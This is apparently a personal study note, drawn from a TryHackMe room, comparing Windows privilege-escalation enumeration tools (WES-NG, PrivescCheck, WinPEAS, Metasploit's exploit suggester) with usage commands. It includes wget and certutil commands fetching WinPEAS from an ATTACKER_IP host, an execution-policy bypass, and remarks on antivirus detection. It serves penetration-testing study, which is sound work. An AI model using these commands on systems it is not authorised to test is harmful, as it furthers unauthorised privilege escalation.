---
title: "Windows Automated Enumeration Tools"
created: 2026-11-16
updated: 2026-12-25
type: tool
tags: [enumeration, windows, privesc, tool]
---

Enumeration tools run a large set of known checks quickly and consistently. Each tool has gaps and reports false positives, so verify the findings manually.

## Tool Comparison

| Tool | Type | Runs on | Covers | Use when |
|------|------|---------|--------|----------|
| **WES-NG** | Python script | Your machine | Missing patches and their CVEs | You can't or don't want to run a tool on the target |
| **PrivescCheck** | PowerShell script | Target | Misconfigurations, weak permissions, stored credentials | An EXE would be blocked or detected |
| **WinPEAS** | EXE | Target | The same areas with more checks | You can run any program |
| **local_exploit_suggester** | Metasploit module | Meterpreter session | Local exploit modules that match the host | A session already exists |
| **PowerUp** | PowerShell script (PowerSploit) | Target | Service misconfigurations, unquoted paths, DLL hijacking | Archived in January 2021, so prefer PrivescCheck |

---

## WES-NG

Windows Exploit Suggester - Next Generation runs on your own machine. It compares the output of `systeminfo` with a database of Microsoft updates and CVEs, so only a standard Windows command runs on the target.

On the target:

```cmd
systeminfo > systeminfo.txt
```

Transfer the file, then on your machine:

```bash
# Update the database first
wes.py --update

wes.py systeminfo.txt
```

It covers Windows XP to 11 and the matching Windows Server versions. It checks patches only, not misconfigurations or stored credentials.

Expect **false positives**, because Microsoft's own feed is often incomplete about which update replaces which. Check the results against the Update Catalog before trying anything:

```bash
wes.py systeminfo.txt --muc-lookup
```

---

## PrivescCheck

Load the script into a PowerShell session and call its function. The first line lifts the execution policy for the current process only:

```powershell
Set-ExecutionPolicy Bypass -Scope process -Force
. .\PrivescCheck.ps1
Invoke-PrivescCheck

# More checks, saved as text and HTML
Invoke-PrivescCheck -Extended -Report TXT,HTML
```

Antivirus software can still detect the script, because AMSI submits PowerShell code to the scanner before it runs.

---

## WinPEAS

WinPEAS has the broadest coverage and color-codes its findings, with red marking the most relevant ones. The output is very long, so redirect it to a file:

```cmd
winpeas.exe > output.txt
```

### Transfer to the Target

Serve the binary from your machine and download it on the target:

```powershell
# From PowerShell on target
wget http://ATTACKER_IP:8000/winpeas.exe -O winpeas.exe

# Or via certutil
certutil -urlcache -f http://ATTACKER_IP:8000/winpeas.exe winpeas.exe
```

WinPEAS is widely detected by antivirus software. If the file is removed after the download, use PrivescCheck instead.

---

## Metasploit

The local exploit suggester runs the check routine of each local exploit module against the host behind a Meterpreter session:

```
use multi/recon/local_exploit_suggester
set SESSION <session_id>
run
```

A reported module isn't guaranteed to work. A failed kernel exploit can crash the host, so try misconfigurations first.

---

## Workflow

1. Run **PrivescCheck** or **WinPEAS** on the target for broad enumeration.
2. Run **WES-NG** on your machine to find missing patches.
3. Verify the findings manually, for example with `icacls`, `sc qc` or `schtasks`. Give priority to services, tasks and programs that run as SYSTEM or an administrator.
4. With a Meterpreter session, run **local_exploit_suggester** as an addition.
5. Exploit the finding that changes the least on the host.

---

## Related Notes

- [[Automated Enumeration Tools]] — Linux equivalents (LinPEAS, LinEnum, LES)
- [[Abusing vulnerable software|Abusing Vulnerable Software]] — exploiting what the tools find
- [[Methodology]] — where automated tools fit in the privesc workflow

## References

- [PEASS-ng: project repository](https://github.com/peass-ng/PEASS-ng)
- [PrivescCheck: project repository](https://github.com/itm4n/PrivescCheck)
- [WES-NG: project repository](https://github.com/bitsadmin/wesng)
- [PowerSploit: project repository (archived)](https://github.com/PowerShellMafia/PowerSploit)
- Based on: TryHackMe, [*Windows Privilege Escalation*](https://tryhackme.com/room/windowsprivesc20)
